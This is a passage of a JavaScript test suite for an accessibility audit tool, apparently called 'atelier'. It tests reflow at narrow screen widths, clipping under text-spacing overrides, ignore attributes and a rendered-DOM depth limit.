    const fits = await reflowOf(`<div class="scroll">${TABLE}</div><div class="scroll">${IMAGE}</div>`, css);
    expect(fits).toMatchObject({ clientWidth: 320, scrollWidth: 320, offenders: [] });
    expect((await judge(REFLOW, { reflow: fits })).status).toBe('passed');

    for (const [body, selector] of [
      [TABLE, 'body > table'],
      [IMAGE, 'body > img'],
      ['<iframe width="600" height="40" title="Map" srcdoc="<p>Map</p>"></iframe>', 'body > iframe'],
      // Boxes that are only as wide as what they hold.
      [`<a href="/map">${IMAGE}</a>`, 'body > a'],
      [`<div class="row"><figure>${IMAGE}</figure></div>`, 'body > div.row > figure'],
    ]) {
      const facts = await reflowOf(body, css);
      expect(facts.offenders.map((o) => [o.selector, o.exempt]), selector).toEqual([[selector, true]]);
      expect(await judge(REFLOW, { reflow: facts }), selector).toMatchObject({ status: 'incomplete', nodes: [] });
    }

    // Here the table makes the paragraph next to it as wide, and that has to be scrolled to read.
    const stretched = await reflowOf(`<div class="grid"><section><p>${'Plain text. '.repeat(40)}</p>${TABLE}</section></div>`, css);
    expect(stretched.offenders.map((o) => [o.selector, o.exempt])).toEqual([['body > div.grid > section', false]]);
  }, 60_000);

  it('does not excuse a bar for an icon that fits the screen, nor a form for the picture above it', async () => {
    const icon = '<svg width="24" height="24"><rect width="24" height="24"/></svg>';
    const css = 'body { margin: 0 } .bar, .form { width: 600px } .bar { display: flex; justify-content: space-between } .form input { width: 100% }';
    for (const [body, selector] of [
      [`<header class="bar"><a href="#home">Shop</a><a href="#menu" aria-label="Menu">${icon}</a></header>`, 'body > header.bar'],
      [`<main class="form">${IMAGE}<p><label>Name <input></label></p></main>`, 'body > main.form'],
    ]) {
      const facts = await reflowOf(body, css);
      expect(facts.offenders.map((o) => [o.selector, o.exempt]), selector).toEqual([[selector, false]]);
      expect((await judge(REFLOW, { reflow: facts })).status, selector).toBe('failed');
    }
  }, 60_000);

  it('asks for review when html or body hides the overflow, or when nothing visible explains it', async () => {
    const box = '<div id="box">Fixed width.</div>';
    for (const css of ['body { overflow-x: hidden }', 'html { overflow-x: clip }', 'html, body { overflow-x: hidden }']) {
      const facts = await reflowOf(box, `${css} body { margin: 0 } #box { width: 600px }`);
      expect(facts, css).toMatchObject({ clientWidth: 320, scrollWidth: 600, clipped: true, offenders: [{ selector: '#box', exempt: false }] });
      expect(await judge(REFLOW, { reflow: facts }), css).toMatchObject({ status: 'incomplete', nodes: [] });
    }
    const unseen = await reflowOf(box, 'body { margin: 0 } #box { width: 600px; visibility: hidden }');
    expect(unseen).toMatchObject({ scrollWidth: 600, clipped: false, offenders: [] });
    expect(selectors((await judge(REFLOW, { reflow: unseen })).incomplete)).toEqual(['document']);

    // Both at once: the page does not scroll, and hides nothing that could be seen.
    const drawer = await reflowOf(box, 'body { margin: 0; overflow-x: hidden } #box { width: 600px; visibility: hidden }');
    expect(drawer).toMatchObject({ scrollWidth: 600, clipped: true, offenders: [] });
    expect(await judge(REFLOW, { reflow: drawer })).toMatchObject({ status: 'passed', incomplete: [] });
  }, 60_000);

  it('leaves a page without a viewport meta to viewport-meta-missing', async () => {
    const facts = await reflowOf('<div id="box">Fixed width.</div>', '#box { width: 1200px }', { head: '' });
    expect(facts.clientWidth).toBe(980);
    expect(await judge(REFLOW, { reflow: facts })).toMatchObject({ status: 'notApplicable', reason: expect.stringContaining('980 px wide') });
    expect((await judge('viewport-meta-missing', { reflow: facts })).status).toBe('failed');
  }, 60_000);

  it('judges a page that its own viewport meta lays out wider than the screen', async () => {
    const facts = await reflowOf('<div id="box">Fixed width.</div>', 'body { margin: 0 } #box { width: 600px }', {
      head: '<meta name="viewport" content="width=device-width, initial-scale=0.9">',
    });
    expect(facts.scrollWidth).toBe(600);
    expect(facts.clientWidth).toBeGreaterThan(340);
    expect((await judge('viewport-meta-missing', { reflow: facts })).status).toBe('passed');
    expect(selectors((await judge(REFLOW, { reflow: facts })).nodes)).toEqual(['#box']);
  }, 60_000);

  it('names the element whose text runs out of a box that itself ends in time', async () => {
    const facts = await reflowOf(
      `<h1>${'Donaudampfschiff'.repeat(4)}</h1><pre>${'x'.repeat(60)}</pre><p><b class="boxless">${'z'.repeat(58)}</b></p><p class="cut">${'y'.repeat(90)}</p>`,
      `body { margin: 0; ${MONO} } h1, pre { margin: 0; font: inherit } .boxless { display: contents } .cut { overflow: hidden }`,
    );
    expect(facts.offenders.map((o) => [o.selector, o.text, o.exempt])).toEqual([
      ['body > h1', true, false], ['body > pre', true, false], ['body > p:nth-of-type(1)', true, false],
    ]);
    for (const { pastPx, selector } of facts.offenders) expect(pastPx, selector).toBeGreaterThan(200);
  }, 60_000);

  it('skips what is fixed to the screen, cut off by its container or in a slider built with a shadow root', async () => {
    const facts = await reflowOf(
      '<div class="bar">Fixed to the screen</div>'
      + '<div class="moved"><div class="bar" id="moved">Fixed inside a transform</div></div>'
      + '<div class="frame"><div class="badge">Cut off by its container</div></div>'
      + '<div class="plain"><div class="badge" id="out">The box around it is not its container</div></div>'
      + '<x-slider><div class="slide">One</div><div class="slide">Two</div></x-slider>'
      + '<script>const s = document.querySelector("x-slider").attachShadow({ mode: "open" });'
      + 's.innerHTML = "<div style=\'display: flex; overflow: hidden\'><slot></slot></div>";</script>',
      'body { margin: 0 } .bar { position: fixed; left: 0; width: 900px } .moved { transform: translateX(0); height: 40px } .moved .bar { width: 700px }'
      + '.frame, .plain { overflow: hidden; height: 40px } .frame { position: relative } .badge { position: absolute; left: 250px; width: 200px }'
      + '.slide { flex: 0 0 800px }',
    );
    expect(facts.scrollWidth).toBe(700);
    expect(facts.offenders.map((o) => [o.selector, o.pastPx])).toEqual([['#moved', 380], ['#out', 130]]);
  }, 60_000);

  it('skips what CSS containment holds in and what lies above the top of the page', async () => {
    const wide = '<p class="wide">Wider than the box around it</p>';
    const facts = await reflowOf(
      `<div class="layout">${wide}</div><div class="paint">${wide}</div><div class="lazy">${wide}</div><div class="above">${wide}</div><div id="box">Too wide</div>`,
      'body { margin: 0 } .wide { width: 900px } .layout { contain: layout } .paint { contain: paint } .lazy { content-visibility: auto }'
      + '.above { position: absolute; top: -200px; height: 100px } #box { width: 340px }',
    );
    expect(facts.scrollWidth).toBe(340);
    expect(facts.offenders.map((o) => [o.selector, o.pastPx])).toEqual([['#box', 20]]);
  }, 60_000);

  it('measures towards the left in a right-to-left page and does not judge vertical text', async () => {
    const rtl = await reflowOf('<div id="box">Fixed width.</div>', 'body { margin: 0 } #box { width: 600px }', { html: '<html lang="ar" dir="rtl">' });
    expect(rtl).toMatchObject({ scrollWidth: 600, offenders: [{ selector: '#box', pastPx: 280 }] });
    const vertical = await reflowOf(`<p>${'Text '.repeat(400)}</p>`, 'html { writing-mode: vertical-rl }');
    expect(vertical).toMatchObject({ clientWidth: 320, vertical: true, offenders: [] });
    expect(vertical.scrollWidth).toBeGreaterThan(400);
    expect((await judge(REFLOW, { reflow: vertical })).status).toBe('notApplicable');
  }, 60_000);

  // "Total due" is 86 px wide and fits; with the text spacing it is 106 px and wraps.
  const LABEL = `body { margin: 0; ${MONO} } .label { margin: 0 0 8px; width: 96px; height: 20px; overflow: hidden }`;

  it('flags a label that is cut off only once the text spacing applies, and none of its near misses', async () => {
    const facts = await spacingOf(
      '<p class="label" id="cut">Total due</p><p class="label eased" id="eased">Total due</p>'
      + '<p class="label grows">Total due</p><p class="label scrolls">Total due</p><p class="label">Total due on the first of May</p>'
      + '<p>Total <span class="unseen">amount in euros</span> due</p>'
      + '<p class="label dots" id="dots">Total due</p><p class="label clamp" id="clamp">Total due</p>',
      `${LABEL} .eased { transition: all 5s } .grows { height: auto; min-height: 20px } .scrolls { overflow: auto }
      .unseen { position: absolute; width: 1px; height: 1px; overflow: hidden; clip-path: inset(50%); white-space: nowrap }
      .dots { white-space: nowrap; text-overflow: ellipsis }
      .clamp { height: auto; display: -webkit-box; -webkit-box-orient: vertical; -webkit-line-clamp: 1 }`,
    );
    const box = (selector, shortened) => ({ selector, tag: 'p', text: 'Total due', cutPx: expect.any(Number), shortened, cutBefore: false });
    expect(facts.clipped).toEqual([box('#cut', false), box('#eased', false), box('#dots', true), box('#clamp', true)]);
    for (const { selector, cutPx } of facts.clipped) expect(cutPx, selector).toBeGreaterThan(2);
    const r = await judge(SPACING, { textSpacing: facts });
    expect(selectors(r.nodes)).toEqual(['#cut', '#eased']);
    expect(selectors(r.incomplete)).toEqual(['#dots', '#clamp']);
  }, 60_000);

  it('applies each of the four values', async () => {
    // Each box has room for its text with three of them.
    const facts = await spacingOf(
      `<div id="lines">Line one<br>Line two</div><div id="letters">Donaudampfschiff</div><div id="words">${'a '.repeat(15).trim()}</div><div id="paragraphs"><p>One</p><p>Two</p></div>`,
      `body { margin: 0; ${MONO} } div { overflow: hidden } div + div { line-height: 24px } p { margin: 0 0 8px }
      #lines { width: 380px; height: 40px } #letters { width: 162px } #words { letter-spacing: 0.12em; width: 340px; height: 24px } #paragraphs { height: 56px }`,
    );
    expect(facts.clipped.map((b) => [b.selector, b.shortened, b.cutBefore])).toEqual(['#lines', '#letters', '#words', '#paragraphs'].map((id) => [id, false, false]));
  }, 60_000);

  it('looks at the box that does the cutting', async () => {
    const facts = await spacingOf(
      // The box that clips is not the container of the text in it.
      '<div class="label"><span class="out">Total due</span></div>'
      // The inner box grows with its text; the outer one does not.
      + '<div class="label" id="outer"><div class="inner"><p>Total due</p></div></div>'
      // The span around the text has no box of its own.
      + '<div class="label" id="boxless"><span class="contents">Total due</span></div>'
      // A strip that cuts its other items off without the spacing too, as a slider does.
      + '<div class="label strip" id="strip"><span>Total due</span> <span>Next item</span></div>',
      `${LABEL} p { margin: 0 } .out { position: absolute; width: 96px } .inner { overflow: hidden } .contents { display: contents } .strip { white-space: nowrap }`,
    );
    expect(facts.clipped.map((b) => [b.selector, b.text, b.shortened, b.cutBefore])).toEqual([
      ['#outer', 'Total due', false, false], ['#boxless', 'Total due', false, false], ['#strip', 'Total due', false, true],
    ]);
  }, 60_000);

  it('counts text pushed off a screen whose overflow is hidden', async () => {
    const row = `<p class="row">${'Menu '.repeat(8).trim()}</p>`;
    const css = `body { margin: 0; ${MONO} } .row { white-space: nowrap }`;
    expect(await spacingOf(row, css)).toEqual({ clipped: [] });
    expect((await spacingOf(row, `${css} body { overflow-x: hidden }`)).clipped).toMatchObject([{ selector: 'body', shortened: false, cutBefore: false }]);
  }, 60_000);

  it('works under a CSP without inline styles, and leaves the viewport and the adopted sheets as they were', async () => {
    await open('<p class="label" id="cut">Total due</p>', LABEL, { headers: { 'content-security-policy': "style-src 'self'" } });
    await page.evaluate(() => {
      window.own = new CSSStyleSheet();
      window.own.replaceSync('p { color: teal }');
      document.adoptedStyleSheets = [window.own];
    });
    const state = () => page.evaluate(() => {
      const { color, letterSpacing, lineHeight } = getComputedStyle(document.getElementById('cut'));
      return { width: innerWidth, height: innerHeight, sheets: document.adoptedStyleSheets.length, own: document.adoptedStyleSheets[0] === window.own, color, letterSpacing, lineHeight };
    });
    const before = await state();
    expect(before).toEqual({ width: 412, height: 839, sheets: 1, own: true, color: 'rgb(0, 128, 128)', letterSpacing: 'normal', lineHeight: '20px' });
    expect(selectors((await probeTextSpacing(page)).clipped)).toEqual(['#cut']);
    expect((await probeReflow(page)).scrollWidth).toBe(320);
    expect(page.viewportSize()).toEqual({ width: 412, height: 839 });
    expect(await state()).toEqual(before);
  }, 60_000);

  it('reads data-atelier-ignore when it finds the element, whatever the page has made of its classes by then', async () => {
    const mark = `<main data-atelier-ignore="${REFLOW}"><p class="label" data-atelier-ignore>Total due</p></main>`;
    const rename = '<script>const p = document.querySelector("p"); addEventListener("resize", () => { p.className = "narrow label"; });</script>';
    const marks = { ignore: ['', REFLOW] };
    expect((await spacingOf(mark, LABEL)).clipped).toMatchObject([{ selector: 'body > main > p.label', ...marks }]);
    expect((await reflowOf(`${mark}${rename}`, `${LABEL} p.label { width: 600px }`)).offenders).toMatchObject([{ selector: 'body > main > p.narrow.label', ...marks }]);

    // The target of an event too, and out of a shadow tree.
    await open(`<div id="host" data-atelier-ignore="inp-estimate-over-budget"></div><script>
      document.getElementById("host").attachShadow({ mode: "open" }).innerHTML = "<p data-atelier-ignore='loaf-long-script'><button>Go</button></p>";
      document.getElementById("host").shadowRoot.querySelector("button").onclick = () => { const end = performance.now() + 60; while (performance.now() < end); };</script>`);
    await page.getByRole('button').click();
    await page.waitForFunction(() => window.__atelierUx.events.some((e) => e.name === 'click'));
    expect(await page.evaluate(() => window.__atelierIgnores(document.getElementById('host').shadowRoot.querySelector('button')))).toEqual(['loaf-long-script', 'inp-estimate-over-budget']);
    const click = cleanEntries(await page.evaluate(() => window.__atelierUx.events)).find((e) => e.name === 'click');
    expect(click).toMatchObject({ target: '#host', ignore: ['inp-estimate-over-budget'] });
  }, 60_000);

  it('reaches the report through the whole audit, except where data-atelier-ignore says not to', async () => {
    const audit = (url) => auditRuntimeUx({
      url, dynamic: true, areas: ['mobile'], write: false, brand: null, timestamp: FIXED_TS,
      dynamicLimits: { settleMs: 100, maxTabs: 1, maxTaps: 1, maxDialogTriggers: 1 },
    });
    const res = await audit(join(DYNAMIC_FIXTURES, 'layout', 'index.html'));
    expect(res.raw.errors).toEqual([]);
    const result = (id) => {
      const full = `atelier/runtime-ux/${id}`;
      const { status, suppressed } = res.raw.rules.find((r) => r.id === full);
      return { status, suppressed, nodes: selectors(res.raw.violations.find((v) => v.ruleId === full)?.nodes ?? []) };
    };
    expect(result(REFLOW)).toEqual({ status: 'failed', suppressed: 1, nodes: ['#plans'] });
    expect(result(SPACING)).toEqual({ status: 'failed', suppressed: 1, nodes: ['#total'] });
    expect(result('tap-target-under-minimum')).toEqual({ status: 'failed', suppressed: 2, nodes: ['#back', '#forward'] });
    expect(res.pass).toBe(false);

    for (const path of [join(REPO_ROOT, 'plugins', 'atelier', 'examples', 'page.html'), join(FIXTURES_DIR, 'e2e', 'clean', 'index.html')]) {
      const clean = await audit(path);
      expect(clean.raw.errors, path).toEqual([]);
      for (const id of [REFLOW, SPACING]) expect(outcome(clean, id), `${id} on ${path}`).toMatchObject({ status: 'passed', nodes: [] });
      expect(clean.raw.incomplete, path).toEqual([]);
    }
  }, 120_000);
});

describe('rendered DOM depth', () => {
  it('skips the rendered re-check with an error when script builds a DOM nested past the limit', async () => {
    const { dir, cleanup } = tempDir('ux-deep-');
    try {
      writeFiles(dir, { 'index.html': '<!doctype html><html lang="en"><head><title>t</title></head><body><main><img src="a.png"></main></body></html>' });
      const deep = `${'<div>'.repeat(600)}x${'</div>'.repeat(600)}`;
      const res = await auditRuntimeUx({
        url: join(dir, 'index.html'), dynamic: true, write: false, brand: null, timestamp: FIXED_TS,
        dynamicImpl: async () => ({ ...emptyFacts(), rendered: { html: `<!doctype html><html><body>${deep}</body></html>` } }),
      });
      expect(res.raw.errors.map((e) => e.message)).toContain('the rendered DOM nests more than 512 elements deep, so it was not re-checked');
      expect(res.raw.errors.find((e) => /nests more than 512/.test(e.message)).phase).toBe('dynamic');
    } finally {
      cleanup();
    }
  });
});
